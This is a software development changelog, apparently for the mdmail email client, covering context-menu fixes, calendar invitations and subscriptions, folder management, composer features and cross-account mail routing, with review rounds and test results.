9. Links off (reported as phishing): Open link, Copy link address and Compose to are off with "Links are off" as their hint. Open link's hint is the link's host. Add to contacts while a contact is being edited asks first ("A contact is being edited": Discard it and add this address / Cancel).
- For v29-thread, two more `Card` arms: `body_page_show` (the card's latest revealed show), `body_page_links_off` and `body_page_remote` (the card's own state; until wired a card's links count as off and its remote content as blocked).

### v29-bodymenu recheck fixes (Opus recheck: all 9 fixed; A to fix)

- A. Open link's host hint shows the right end (`host_hint`): the registered name always whole (two labels, or three under a country's second level such as `co.uk`; there is no public suffix list in the app), then as many labels to its left as fit in 32 characters, an ellipsis on the left (`www.paypal.com.secure-login-verify.example.ru` shows `…secure-login-verify.example.ru`). International names show in their ASCII (`xn--`) form, so a look-alike shows as what it is.
- B. Behind a proxy the name is not looked up here (a proxy-only network resolves nothing locally): only what the address itself says is checked (an IP address, a local name such as localhost or .local); with no proxy every address the name resolves to is checked and the connection pinned, as before. The fetch walks its redirects itself (`fetch_image`, `feed_guard::plan_hop` per hop, one proxy decision per scheme, host and port).
- C. Every guard refusal reads as the picture's (`picture_refusal`), never the calendar's.
- D. The message rows' labels (star, read) come from the menu's own message (`menu_message`: the list's copy, or the open message only when it is that one); Report phishing asks only for the menu's message and only while it is the open one (`phish_target`), else says to open it.
- E. While a remote picture is fetched the status says "Getting the picture…"; when the user moves to another message (or starts another fetch) the result is dropped and no save dialog opens (`fetch_current`).
- Copy image: at most 16,000,000 pixels.

### v29-bodymenu: the menu in conversation cards (after v29-thread, v29-consist)

- Card pages use the reader's shell (`mailview::shell_html`, `body_menu::JS` after it, `menuAttach` in its `fix`, `_s` per frame, `__bb.cur()`) and its IPC parsing, so a card page's `ctx:` report already arrived as `WebEvent::Body` from its tag; `thread_web::card_web_event` now sends it as `body_hit(BodyPage::Card(owner))`.
- The `Card` arms (`window/body_ctx.rs`): the slot is the card's `card_slots` rect while its page is placed; the show is the card page's latest show (`thread_web::card_page`: `seq` when it is also the view's own latest; not the last revealed, and a page parked under the open menu still counts); script and focus go to that page; links off is the card page's own switch (`MailWeb::links_off`), remote content the card's (`images_blocked`); the message is `card_message(id)`.
- A card's actions under Select all (`body_message_items`): the card menu's commands on that message (`Cmd::CardAnswer`, `Cmd::CardMail`: from its own mailbox, Delete and Archive through the shared question `ordinary_action_asks` / `Ask::Mail { card: true }`), Move to, Report phishing and Find emails from; star and read labels from that card's message. Report phishing for a card asks in the menu ("Report this message as phishing?": Report and move to Junk / Cancel) and reports that message with the banner's own `phish::report` on a worker, its page's links off; the demo sends nothing (`mark_phishing_local`).
- An expanded card drawn as text (`reader_pane::card_text_at`): the same menu for that card, Copy and Select all on its own text.
- Keys: a key forwarded from a card page records the card (`BodyUi.key_card`) while it is handled, so Shift+F10 opens that page's menu; a repeat (`KeyPress.repeat`, consist's flag from the page) never opens it again.
- Automation: `body cardat ID X Y`, `body cardselect ID TEXT`, `body cardclear ID`, `body cardkey ID` (Shift+F10 and its repeat), `body scroll DY`; the probe lists the card slots and pages. Demo: in `mockups-html` the conversation card before the open message (row 8's `-m104`) is the digest's HTML page.
- Checked in the demo (review/scripts/v29_bodymenu_cards.py): an expanded card's text, link, picture, selection, Shift+F10 once, and Delete from its menu with Confirm before deleting on (the shared question, then only that card's message goes).

### v29-bodymenu card recheck fixes

1. Open link and Compose to follow the page's own links-off state, read when the row is chosen (`follow_link_with(.., body_page_links_off(page))`): a card reported as phishing opens nothing even while the open message's links are on.
2. A card's Report phishing turns its links off, marks it and drops it from the conversation (`conv_drop`, as Report spam) only once the report succeeded (the demo's counts as succeeded); a failed report changes nothing.
3. The keyboard goes back to the page after the menu (Escape, a click beside it, a copy) when the page's show is still on screen (`body_page_show`, placed or parked under the menu: `card_show`), not only when it is placed: before, a page parked under the menu never got it back. Reader and card pages.
4. Shift+F10 on a card drawn as text: the card whose text was last pressed in (`sel_card`), else the conversation ring's card, opens its menu at its caret line (`reader_pane::card_caret_point`); the ring on a card with a page opens that page's.

### v29-bodymenu: real right-click fix (v32-bodyfix, 2026-12-03)

Owner: with a real account, a right-click in an HTML mail did nothing. The automation never used the page's `contextmenu` listener (`body at` calls `__bb.ctxAt` straight into `hit()`), so its mistakes shipped unseen.
- Root cause 1 (every page, reader and cards, mouse and Menu key): `body_menu::JS` saved `isTrusted`'s getter off `Event.prototype`. `isTrusted` is [LegacyUnforgeable]: an own, non-configurable accessor of each event, with none on the prototype; the saved getter was undefined, `cm` threw at its first line into its own `catch`, nothing was posted, and WebView2's own menu is off. Now `tr(e)` reads the event's own descriptor (`Object.getOwnPropertyDescriptor(e,'isTrusted')`), which a message cannot shadow. Checked live: in the WebView2, `Event.prototype` has no `isTrusted` and a new event has its own.
- Pointer or keyboard is the event's own word now: Chromium gives the right button's `contextmenu` `button` 2 and the keyboard's (the Menu key, Shift+F10) -1. The old guess (a right button in the last 1.5 s, from mousedown/mouseup listeners that never ran either) put a Menu key pressed soon after a right-click at the page's corner. Those listeners are gone.
- Root cause 2 (unified-inbox rows): the reader's open row id carries its login, the fetched message has the server id, so `body_page_show` never matched and every report of such a page was dropped. It compares through `unified::real_id` now (`page_is_open`), and `body_page_msg_id` is the list's row id (the reader's open row, a card's own id): `rx.menu_for`, the staleness check, the picture fetch and the message actions take the list's ids and the list's way (`act`, `act_in`, `ask_phishing`, `card_act`), where another login's row is refused today and routed by v31-xacct.
- A background (automation) window never moves native focus from the menu (`body_page_focus`), as the reader's F6 path already does: WebView2's focus move brought the test window to the front.
- Other page scripts checked for the same mistake: every other saved getter (SHELL_JS, the reader tools, the body menu) is an ordinary prototype accessor; the code-copy button reads `e.isTrusted` off the event itself. Nothing else threw this way.
- Proof with real trusted input: `tools/cdp_bodymenu.py EXE OUTDIR [--expect-closed]` starts the demo (`mockups-html`, background window, throwaway profile) with WebView2 remote debugging (`WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS=--remote-debugging-port`) and sends CDP `Input.dispatchMouseEvent` (right button) and `Input.dispatchKeyEvent` (ContextMenu, Shift+F10) into the reader's page (row 2) and a conversation card's page (row 8, `-m104`), checking the `body` probe each time. CDP keys reach the renderer past WebView2's accelerator hook, so its Shift+F10 is Blink's keyboard `contextmenu` like the Menu key (the app's own Shift+F10 path is `body key`). Before (the owner's mdmail-pin4, same page code as main 3239f22): `--expect-closed` passes, every case stays closed. After: every case opens, pointer at the clicked point, keyboard under the selection or focus, the window never in front. Rerun it after any change to the page scripts. Not covered live: a unified row (the demo has no unified inbox; `a_unified_row_page_is_the_open_message`).

#### v32-bodyfix round 2 (after v30-pin)

- Merged main 946c23c (v30-pin: the body menu as a submenu tree): only CHANGELOG conflicted; `tools/cdp_bodymenu.py` after the merge: all six cases open, the window never in front.
- The menu key on a row's Actions button (`list_menu_key`, `list_menu_key_target`): Shift+F10 or the Menu key there opens that row's own Actions menu (`row_action(More)`), as Enter on it does; on the list itself the right-click rule stays (`context_key`: the selection when the cursor row is in it). Before, with A, B and C checked and the keyboard on B's Actions button, Enter acted on B and the Menu key on all three.
- Undo in every one-line field the app makes: the calendar subscription dialog's address and name had none (`cal_dialogs::SubDlg`). A guard test (`textin::tests::every_one_line_field_has_undo`) fails on any `FramedField::new()` / `TextField::new()` in the sources without `with_undo()` / `set_undo(true)` in that statement (an exception says `// no undo:` and why). Not reachable from the app (toolkit asks): the settings form's text rows (`settings::Form`, its fields private) and the command palette's search (`palette::Palette`); the Move picker's "Find a folder" is no text field (a typed `String`, no caret), so it has no undo either.

## v31-calhook: calendar hookups (v31-calhook, 2026-12-02)

ROADMAP "Order from here" item 2. Every row was checked against main 8a30a5c first: none was done (S-keyless-049 had no key at all). Mockups: `cal-allday`, `cal-more`, `cal-import`, `cal-subscribe`, `mail-invite-cancel`, `mail-invite-counter` (built from the approved cal-week and mail-reader-banners), probes for each, light and dark.

- **G-001, G-002, G-098 (invitation banner).** "Remove from calendar" asks in the banner first ("Remove it from your calendar? Nobody is notified." / the whole series / this occurrence; Remove and Cancel), as the phishing report and the unsubscribe do: the app's rule for what cannot be undone. Bulwark removes at once. Then `invite::remove_cancelled` (planned again on the calendar as it is now, no scheduling messages). "Apply proposed changes" runs `invite::apply_proposal` at once, as Accept does (the server tells the attendees). Both, and the RSVP answers, now run as the message's own login (`reader::open_client`), not the session's: a unified row of another signed-in login was answered as the wrong account. Done hides the button; a gone or newer event (`ERR_GONE`, `ERR_OUTDATED`) stops offering it, any other failure leaves it for a retry. After a change the open calendar and the reminders read again (`calendar_changed`). No undo: the removed event has no undo in Bulwark either, and the calendar has none for a delete.
- **G-003 (all-day strip).** `allday::layout` drives the Day/Week strip: at most three rows, a fuller day shows two chips and "+N more", the gutter shows "+N" and a chevron (Bulwark's toggle) and opens every row; a day's "+N more" opens it too. The pitch stays the app's (22 px), so the mockups' week does not move.
- **G-004 (import).** More > Import…: an .ics/.ical/.ifb file (10 MB at most, Bulwark's limits) is read by the server (`cal_extra::parse_ics`), then the dialog lists its events with a tick each (Select all / Deselect all), the calendar they go to (the default first; own writable event calendars only) and, when the file carries reminders, "Keep the reminders in the file" ticked (D-M4-09). `import_events` skips a uid already in the target and links one from another calendar. The demo reads the file itself (`demo_cal::read_ics`). Import from a URL (Bulwark's second tab) is not built.
- **G-006, G-106 (webcal).** More > Subscribe to a calendar…: web address, name, colour (the event colours), refresh interval (15 min to a day); plain http shows the warning box live and is accepted with it; a local or LAN address is refused when Subscribe is pressed (`feed_guard::precheck`), and `save_subscription` / `refresh_feed` check every fetch again. Feeds whose interval passed are read after the calendar loads and once a minute while the Calendar is open; More > Refresh (F5) reads every one; a subscribed calendar's right-click menu has Refresh now, Edit subscription… and Unsubscribe… (asked first). The live test checks the refusals; a positive subscription needs an internet feed and was not run live.
- **G-100 (reminders).** The other signed-in logins get runners of their own (`Shell.other_reminders`, connected on workers through `unified::client`), fetched and ticked with the session's; their reminders name the login on the calendar line. Snooze finds the runner by its owner key; Open on the session's own reminder now goes to the event's day in the calendar (it said "the calendar is not built yet (U8)"), another login's names the login to switch to. Two logins that share a calendar ring its events once each.
- **G-102, calendar part (resize).** A timed event's top or bottom edge (Day and Week, writable calendars) takes a drag: quarter hours (Bulwark `draggedMinutes`), at least 15 minutes, held inside the day and the shown hours unless the event already lies past them; an edge the shown hours cut off has no handle. The block is drawn at its new size while dragged, a grip shows under the pointer, the cursor is up-and-down; a series asks which occurrences. Saved through the editor's own path (`Editor::resized`, `run_save`).
- **S-keyless-049 (Calendar opens in).** Settings > Calendar > Views: Month, Week, Day, Agenda (`calendarViewMode`, default Month as Bulwark). Like Bulwark's one persisted viewMode, a view picked in the calendar is remembered there (Tasks is not one of the choices). Device-local: in the sync's deny list, as Bulwark keeps it in its calendar-storage.
- Also fixed on the way: the head's More menu hung at the window's corner when opened before a draw (it now follows its button each frame).
- Automation: `cal more|import|subscribe|dialog [url|name|ok|cancel]|subref|subedit|unsub|resize|demo allday`, `invite-demo cancel|counter` (the reader's demo invitation).
- Live (local Stalwart, alice and bob, `cargo test live_calhook -- --ignored`): 22 checks pass (import with and without reminders, again skipped; resize; cancellation refused from a stranger, removed, then gone; counter applied, then nothing to change; four local/LAN feeds and a stored one refused, no calendar made; bob's reminder rings from his own runner). Its own events, and the update mail the applied proposal sent bob, are removed at the end.
- Not done: a toolkit time list (separate re-pin lane); import from a URL; a colour picker beyond the eight colours.

### v31-calhook review fixes (Opus review of 694093e)

1. Remove from calendar's confirmation: Cancel is action 0 (where the asking button was), Remove 1; a confirm within the system's double-click time of the press that asked is ignored (`reader::invite_confirm_ready`, `confirm_at`). The reader draws the first action filled, so Cancel leads, as the app's confirm dialogs do; mockup updated.
2. Apply proposed changes: only when the message is verified (no trust warning), not sent by the user, and its sender is an attendee of the stored event who is not its organiser and not one of the user's addresses (`invite::proposal`). Only the time is written (`invite::PROPOSAL_KEYS`: start, duration, timeZone, showWithoutTime); other proposed changes are named "Also proposed, not applied". Bulwark (buildProposalPatch, banner:267) also applies title, description, places and meeting links, and asks only that the sender is a participant.
3. calendar.json: `reminders::update_state` (one process-wide lock, temp file renamed over, a damaged file moved to calendar.json.bad) for acks, last checks and subscriptions; the sign-out's wipe takes the same lock. `refresh_subscriptions` merges its results into the records as they are after the network round (`merge_refreshed`: removed ones stay removed, a changed address keeps its state); edit and unsubscribe patch their own record. The window runs one subscription job at a time (`feeds_busy`): Edit, Unsubscribe and Subscribe wait for a refresh and the reverse.
4. Reminder runners come from the window's account list; a login the server turned down (`unified::login_rejected`) loses its runner, also when the read comes back. Two signed-in logins that see the same shared calendar did ring twice (each reads the event, under different names): `reminders::ring_once` keys a reminder by server, real account, event, alert and time, and the runner that rang it first keeps it.
5. The import's file read runs on the worker; the due-feed check uses the subscriptions of the calendar's last read (no file read per reminder tick); the other logins' list is the window's (no keychain read per fetch).
6. Resize: an event that ends after midnight keeps its end and has no bottom edge; `set_view` drops a resize. "Refresh now" during a refresh says one is running; "Reading the calendar again…" is cleared when the read ends. Feed guard: a feed reached over https is not followed to http (refused, named); `::ffff:0:a.b.c.d` is judged by its IPv4.
- Tests: 1929 passed (new or extended: the reader's cancellation and proposal test, invite proposal tests, state threads and damaged file, ring once, merge_refreshed, resize math and edges, the https-to-http and translated-address guard tests). live_calhook: 23 checks pass, accounts left as found.

### v31-calhook recheck follow-ups (Opus recheck of f2ce894)

1. A COUNTER is judged by its sender against the attendees of its own data (`invite::trust`): a proposal that carries the whole attendee list (another attendee's earlier answer first) is no longer a mismatch. When Apply is withheld for an unverified message, or the user's own, the banner says "Not offered: …".
2. A timed feed refresh asks the file which feeds are due now (on the worker), and the reply stamps `lastRefreshed` into the cached records, so a failed calendar read does not make the next tick read them again.
3. `write_state`: a rename the system refuses is tried five times (20 ms apart), then the file is written directly.
4. `read_state`: only a missing file is an empty state; any other read error is returned, nothing is written (`update_state` gives Err, the readers get an empty state).
5. Sign-out: the wipe removes calendar.json under the state lock; subscription and reminder writes from before a sign-out are refused (`reminders::run_gen`, `update_state_while`; a new subscription's calendar is removed again); `forget_owner` drops the account's subscriptions with its acks and last check.
- The two-action cancel banner (Cancel filled, Remove quiet) matches mail-invite-cancel.html; `rang` is cleared with the runners.
- live_counter_banner (ignored, local Stalwart): bob mails alice a real COUNTER (Carol's acceptance first in it); alice's reader reads it (`loaded`, `load_invite`, `invite_loaded`), the banner offers Apply, lists the time and names the title as not applied, the banner's call applies 14:00 and keeps the title. Everything of it is removed. The GUI itself was not driven (no signed-in session in automation without the Credential Manager).
- live_calhook: 22 checks (the earlier "23" was a miscount).

## v31-folders — Folders and mail moves

- Settings > Folders owns subscriptions, the bundled folder icons, counter modes and the six standard role selectors. A delivery-role change uses the existing confirmation wording and defaults to Cancel. The worker checks the relevant assignments again before writing. Recovery being unavailable on the server does not lock folder controls.
- Sidebar context menus own pinning, notification mutes, and marking a folder or the whole tree read. Folder drag uses before/after insertion lines or a highlighted folder for nesting. It preserves the pinned and standard groups and refuses cycles. These actions use the existing account write queue and reload the affected views.
- Folder export offers EML ZIP or MBOX. A partial or cancelled disk write does not replace the destination; After export can move only the saved messages still in the source and asks with Cancel selected. Import accepts EML and MBOX, with an option to keep MBOX names as subfolders. Message menus copy to a writable folder in another connected account (`Email/copy` within a login, raw `Email/import` across logins).
- Main already had single-message EML export, marking one folder read, the sidebar's folder creation/rename/move/delete, message drag and pane resizing. Those remain available. Shared mailbox management in the sidebar and external file drag are outside this lane.
- Local Stalwart: tagged alice/bob folders and messages exercised subscribe/unsubscribe, role assignment and clearing on a test folder, tree read, reorder/reparent, EML/MBOX import, ZIP/MBOX export, the saved-ID follow-up move, and both copy routes. Both accounts read back at their starting state after cleanup. No submission or credential-store access. The live server was exercised through the Rust backend; the window paths were exercised with isolated background demos.

### Review fixes

- Confirm all Trash, Spam and Archive assignments and removals, and name any role a target gives up. Before writing a new Trash or Spam holder, revoke that account's consent and retention history for the affected roles; ask again before deleting from the new holder. A first write explicitly refused without updates restores retention, while an uncertain or partial write leaves it off. After export also waits for its confirmation to settle.
- Keep folder icons and counters by account, projecting the selected account's plain mailbox-ID maps for settings sync and backup. On upgrade, migrate flat maps to the remembered sync owner, or the first connected account when there is no owner. Delayed folder reads cannot repopulate another account's Settings rows.
- Import and copy run independently of interactive writes. The nonmodal progress card can cancel before the next message; an import finishes filing messages already uploaded in its current batch. The saved-ID follow-up rechecks membership on each of up to two retries when mail changed since the read.

## v32-composer — Composer

- N-005/G-078. The local spelling checker underlines misspellings in the composer while typing. Right-click offers replacement, Add to dictionary and Ignore. Settings > Composing controls underlines and the language. The default uses the system language. Words added to the dictionary stay in the mdmail profile and ignored words last for the app session. The proofreading controls go to the previous or next spelling issue. No grammar service is used.
- G-034/G-035. Templates lists the active account's Stalwart metadata templates. Insert uses the body caret and fills the subject if empty. The fill dialog offers template and built-in defaults, a preview and Insert as written. Quick save stores a plain-text template and omits inline images. It keeps the current draft open.
- G-058. Plain-equivalent CID drafts open in the composer with atomic image markers and a preview strip. Rich external drafts open in the reader. The existing mdmail quote format keeps its original quoted HTML. The MIME parts retain their original blob bytes and Content-IDs. Marker deletion is undoable. Copying a marker adds another reference to the same MIME part. Literal `[Inline image N]` text and authored quote content are preserved before saving or sending.
- G-077. Priority survives save, reopen and Undo send. The subject chip adds an optional classification with the generic labels Public, Internal, Confidential and Strictly confidential. The latter two write Sensitivity and a send-time subject prefix. The label travels in SIO-Label. No label is the default. Stalwart does not supply Bulwark's administrator-defined policy to this client.
- G-075. The @ picker offers current recipients first, then matching contacts, recent recipients and addresses from the Stalwart directory when advertised. Mentions appear as @Name in the plain-text composer and follow the existing To/Cc preference.
- G-095/T-001. Schedule send has presets and a custom month, date and time in the system time zone. Confirmation validates the selected time against the advertised send horizon. After merging v30-pin, Time opens the toolkit's quarter-hour list. The keyboard can still enter any minute.
- Loopback Stalwart test `live_composer_parity` sent only to Bob. It verified the reopened image, original bytes in delivered mail, priority, classification, custom time submission and cancellation, template metadata and cleanup. It exercised the directory lookup. The GUI was exercised separately with an isolated background demo.
- On toolkit 0ac7189, the full suite passed 1,974 unit tests and the version-resource test. The background demo exercised the settings, spelling replacement and proofreading, template fill and quick save, directory completion, classification, reopened inline previews, and selecting and typing a custom time. The 10 light and dark mockshot screens passed all 102 probes. Review images are in `review/img/v32-composer/`.

### v32-composer review

- Recovery records the body HTML and its inline CIDs, blob IDs, names, types and sizes. Recovery with incomplete metadata saves a separate draft. Stalwart must accept the replacement MIME before the previous draft is retired. An extracted image blob can belong to that earlier draft, so the next save or send resolves its CID against the current saved draft's MIME parts.
- Spell checking runs off the UI thread after a short typing pause. The last checked ranges survive edits outside the affected text. Underline geometry is cached for the visible area, and the right-click menu includes the standard editor actions. Personal words are exported with Settings and restored on import.
- Every send strips configured classification prefixes from the start of the subject and its leading reply and forward chain. The Bulwark generic preset applies a prefix for Confidential and Strictly confidential, so mdmail keeps those prefixes. [Bulwark classification guide](https://bulwarkmail.org/docs/guides/organisation/classification-labels#what-goes-into-the-message) · [Bulwark presets](https://github.com/bulwarkmail/webmail/blob/main/lib/classification/presets.ts) · [Bulwark subject handling](https://github.com/bulwarkmail/webmail/blob/main/lib/classification/labels.ts)
- Owner decision. With Plain text only enabled, a reopened draft retains HTML while it still carries existing inline images. The setting sends other messages as plain text.
- The loopback Stalwart advertises 30 days of delayed send but enforces 7 days over SMTP. The first rejection gives the limit and the current client remembers it for scheduling and validation without changing the requested send time. The 30-day boundary and the enforced 7-day boundary were exercised. At 7 days minus a minute the server accepted and cancelled the submission. At either limit plus a minute the client refused it. The separate three-minute cancellation left no mail in Bob's account after the deadline.
- In an isolated background window, held Enter neither opened Schedule nor confirmed Schedule send. A fresh press performed each action once. Add to dictionary persisted in `mdmail/profiles/mockshot/prefs.json` and stayed in effect after restart. Settings export and import covered the dictionary in the test suite. The mention picker offered a current recipient, a contact, a recent-only recipient and a directory entry.
- Seven key-to-captured-frame samples on a 239 KB body with a 3,000-line open quote and a 105,000-byte paragraph gave a median of 4,252 ms before and 100 ms after with spelling enabled. With spelling off the medians were 146 ms and 99 ms. These include application automation and PNG capture. The incremental spell-check test also bounds how much text reaches the checker after a local edit.
- The loopback MIME fixtures exercised a Bulwark-format inbound SIO-Label and the documented Confidential headers on mail delivered to Bob. The signed-in native window opened the rich CID draft in the reader and typing plus the autosave wait left its server HTML byte-identical. After a hard kill, the restarted window's Restore button saved the edit with the original PNG bytes. The recovered draft reopened, took another edit and sent to Bob with the same PNG bytes. An invalid replacement blob left the original server draft intact.
- The full suite passed 1,979 unit tests and the version-resource test. A New York DST unit test rejects a skipped spring time and chooses the first occurrence of a repeated fall time. The warning-free release passed all 102 mockshot probes across ten light and dark composer screens. Review images are in `review/img/v32-composer/round2/`.

### v32-composer recheck

- Literal `[Inline image N]` text is preserved throughout composer, quotes and recovery. Only internal image-marker graphemes are handled as tokens.
- A failed submission retires its known send copy and keeps the original. Failed draft deletions are queued in the client session for the next successful save on that account.
- Only Confidential and Strictly confidential have configured subject prefixes. The send path strips these case-insensitively and accepts a trailing colon.
- The editor gate checks image elements. MIME binding also follows other local CID references in quotes, including background attributes and CSS background URLs. An octet-stream part can qualify as a raster image through its filename or detected PNG, JPEG, GIF or WebP content.
- Spelling snapshots follow a body revision, including asynchronous reloads. The underline geometry is cached by viewport. Only visible issues get individual range geometry. The visible image list is cached until the body changes.
- Render-only timings with spelling on used a 3,000-line open quote and a 104,871-byte paragraph. Median and p95 in milliseconds went from 221.5/239.2 to 46.6/59.5 for caret movement, from 189.1/198.3 to 45.5/109.9 for scrolling, and from 115.3/208.8 to 78.7/130.8 for typing. The slowest scroll paint went from 203.6 to 275.3 ms. The timing excludes screenshot capture and presentation.
- The live loopback recheck left the Drafts count at one after an eight-day schedule was refused, kept the original draft, delivered `[Internal] x` unchanged without a classification, and reopened an mdmail reply draft with octet-stream inline parts. Bob received the image and the background with their original MIME types, CIDs and bytes. The initial test cleanup emptied the two local fixture mailboxes. All 19 original messages were restored from the pre-test server data and verified by message bytes, mailbox memberships, keywords and received dates. The corrected test cleaned only its own fixtures, and the post-test audit found all 19 restored messages.
- The background marker check sent a synthetic printable key and a separate committed-text event at the end of the image marker. Each inserted its character once in a new paragraph, and the outgoing MIME retained the image. Physical keyboard input was not exercised.
- The merged tree passed 1,999 Rust tests plus the version-resource test. The release built without warnings. All 102 probes passed on ten light and dark composer screens in `review/img/v32-composer/round3/`.

### v32-composer merge recheck

- Merged main at 64a2952 with toolkit f43818d. The composer uses the shared caret style and text-area drawing, keeps its spelling and scroll overlays, and takes Undo, Redo and the other edit rows from the toolkit. The cross-account missing-attachments mark stays in saved and recovered drafts. Creating a replacement must succeed before retirement of its original.
- Draft cleanup skips IDs held by the active and parked composers when the save starts. A deferred deletion expires three minutes after its first failure. Later failures keep the original expiry.
- Spelling probes one issue at a time when the toolkit returns its geometry. For a fully offscreen paragraph the search checks only its remaining range. Normal typing and other known replacements update quote offsets directly and recount image markers only in the affected paragraphs. Undo and whole-body replacements retain the general tracking path.
- Render-only checks used a 3,000-line open quote, a 104,871-byte paragraph and no screenshot capture. In the reverse-order repeat, median and p95 in milliseconds went from 48.0/151.8 to 49.5/150.2 for caret movement, 715.5/875.7 to 618.1/865.9 for scrolling, and 253.7/533.5 to 252.3/679.3 for typing. With spelling off, the typing median went from 52.2 to 63.1 ms. The first run was slower after the change across all medians, so the runs do not establish a general render speedup.
- Toolkit request. Expose the visible byte range and batch range geometry against the existing paragraph layout. Repeated word-rectangle queries currently rebuild the long wrapped paragraph. Reusing its layout across drawing, scrollbar queries and decorations would reduce the cost of a single 105 KB paragraph.
- On loopback Stalwart, Alice copied a CID image from a fixture in Bob's account, saved a reply with the missing-attachments mark, reopened it, and sent it to Bob. The saved and recovered draft kept the mark. The delivered message kept the CID and exact PNG bytes and omitted the private draft header. Cleanup deleted only tracked fixture IDs. The audit kept all 12 of Alice's and 7 of Bob's pre-existing messages.
- The full suite passed 2,022 tests plus the version-resource test. The warning-free `mdmail-composer4.exe` passed all 112 mockshot probes across 12 light and dark screens in `review/img/v32-composer/round4/`. The focused body caret matched the merge baseline pixel for pixel in both themes. Background input also exercised spelling-menu Undo and Redo and opening and closing the custom time list.

## v31-reader — Reader, sender, search and row actions

- Reader and attached messages decode bounded `winmail.dat` containers, unwrap their attachments and prefer the normal MIME body when present. Reader More adds source, forward as `.eml`, Save to Files, quick Sieve rules, confirmed Block sender, and a prefilled Contacts editor. Body context menus reuse their existing message commands.
- Reporting phishing in a row, selection, reader or conversation uses the shared Cancel-default confirmation. Undo restores mailbox memberships and keywords; a delivered report cannot be recalled. Reader and expanded-card Delete use the same confirmation, including when only part of a selection is permanently deleted. Repeated keys cannot accept it.
- Mail search uses server snippets and local highlights. Ctrl+K > Search everything queries Mail, Contacts, Calendar and Files for the active login. Rows support `$pinned`, configurable hover actions, an optional Actions button, and verification-code copy. HTML `<pre>` blocks offer Copy code. Settings > Accessibility is the single home for row controls.
- Already merged: External sender, BIMI and sender pictures, read receipts, and search chips and suggestions. Printing and swipe remain cut; this lane does not restore list tabs, custom columns or structured-mail cards. Rules and phishing writes run on the active login’s own mail. The toolkit revision stays pinned; mdmail draws its own highlighted text runs.
- Loopback Stalwart verified source bytes, forwarded drafts, TNEF extraction, mail snippets, pinned-first sorting, Files, phishing delivery and Undo, rule creation, and cleanup of tagged mail, files and rules. Isolated background demos also checked result navigation in all four search scopes and held Delete in the HTML reader and an expanded Trash card.

### v31-reader round 2 (review fixes)

- winmail.dat: `attachments` stays the server's list (real blob ids) for forward, reply, drafts and export; the files inside it go in a display-only `_tnefAttachments` (`tnef::shown_attachments`), used by the reader's chips, cards, Download all, thumbnails and headers. A prefetch no longer downloads or caches a winmail.dat message (the open decodes it), and Download all decodes each winmail.dat once (`tnef::Batch`).
- Copy code: the buttons are drawn in the reader shell's own document over each visible `<pre><code>` block, so mail CSS cannot restyle, hide or stretch them. A click must be trusted and is checked again (as drawn, a small box at the block's top right, the block showing). Only the text that shows is copied (no display:none, transparent, tiny, clipped or moved-away runs), and the toast previews it. Covered by a headless Edge test (`copy_code_in_a_real_browser`, `--ignored`).
- Own client per row: `Shell::row_client` reaches a unified-inbox row through its own login (`unified::cached`) and the shared account it came from. The reader, conversation cards, the conversation refresh and Load full message now read through it, and so do mark read, View source, Forward as attachment, Save to Files, attachment open, save, Download all, thumbnails and Save as .eml. Across logins a blob is downloaded and uploaded; within one login it goes through Blob/copy (`reader::carry_blob`). When that login is not connected, the blob items are not offered.
- Shift+F10 and the Menu key on the list act as a right-click on the cursor row (`MessageList::context_key`, the same as v30-pin's); Enter and Space on the Actions button stay row-specific.
- Actions (`act_in`: star, read, move, delete, tag and the rest) on another login's unified-inbox row are refused with a reason: they were written through the active login, where the row's bare id is some other message of that account. Routing them per login: done in v31-xacct below. An invitation that came to a shared account is read through that account, but answered from the login's own calendar (`invite::answer` uses the login's primary calendar account), not as the shared account.
- Phishing: another login's row gives its own reason; the selection bar's More menu offers it only once an address is set; a report goes out only for the active login's own rows, and only when the message has the same blob as the confirmed one. The unused `phishflow::jobs` and `reader::ask_phishing` were removed.

## v31-xacct — Every write on a unified row goes to that row's own login and account

- Mail actions (`act_in`, so the list, the reader, conversation cards, hover actions, keys, drag to a tag and Mark all as read on All inboxes): star, read/unread, pin, tags, move, archive, delete, delete for good, spam/not spam. Each group of rows goes through `Shell::write_client`: the row's own login, scoped to the shared account it came from (`reader_actions::route`, the same client `row_client` reads with), in that account's write lane (`writeq::key` is base and account). A selection over several logins or accounts is split per account (`by_source`) and per folder role, one Undo for all. The only refusal left is a login that is not connected here ("<login> is not connected right now… Nothing was changed."), checked before anything changes; a login gone between the change and the write puts the rows back.
- Folders of the row's own account: the role a row acts from (Delete in its Trash is for good, Spam in its Junk is Not spam) is read from that account's folders (`unified::remember_boxes`, kept from the unified fetch; `mail::message_roles`), also for conversation cards and the reader's receipt offer. The active account's folder counts are not moved for another account's rows (their folder ids are that account's). Archive, Trash and Spam go to that account's roles (`move_to_role` through its client; a shared account through `shared_apply`, which now also destroys on a delete for good, marks read on "Move to Trash and mark read", pins, and treats a refused call as a failure). The Move picker lists the row's own account's folders (read once if the unified fetch did not), and its choice says which account it is of (`movein:`); a move to a folder of another account, including a drop of another account's rows on the sidebar (no folder lights under them), is refused with the reason and points to Copy to account. A move's toast names the folder of the row's account.
- Undo of a move goes back account by account through the same login and lane (`undoing::undo_move` groups by source); a mark's undo is the opposite mark through the same routing.
- Reader banners (`on_server`): the read receipt goes out from the message's own login (its identities, Sent folder, submission) and `$MDNSent` is set through the client of the message's account, never on the same id in the account on screen (`mdn::send(login, owner, ..)`; it refuses two different logins). The unsubscribe mail goes from the message's own login. Invitations are answered from that login's own calendar. When that login is not connected the banner says so and nothing is sent.
- Lane order: mark-read on opening (`writeq::seen`) and every later action on the same row use the same client, so the same lane: a Mark unread right after opening ends unread. Tested with recording fake clients (`a_shared_rows_mark_read_and_next_action_share_one_lane_in_order`).
- Reply and Forward of another account's message: the composer stays the active login's, as in Bulwark (it sends from the signed-in account's identities; Forward as attachment already did this). The original's attachments and the quote's inline pictures are carried into the active account first (`reader::carry_blob`: download and upload across logins, `Blob/copy` within one); until they land the composer neither sends nor parks ("Wait for the attachments to finish copying…"). Nothing is marked answered or forwarded on the same id here (`compose::not_answering`). A login that is not connected: the composer opens without them and says why.
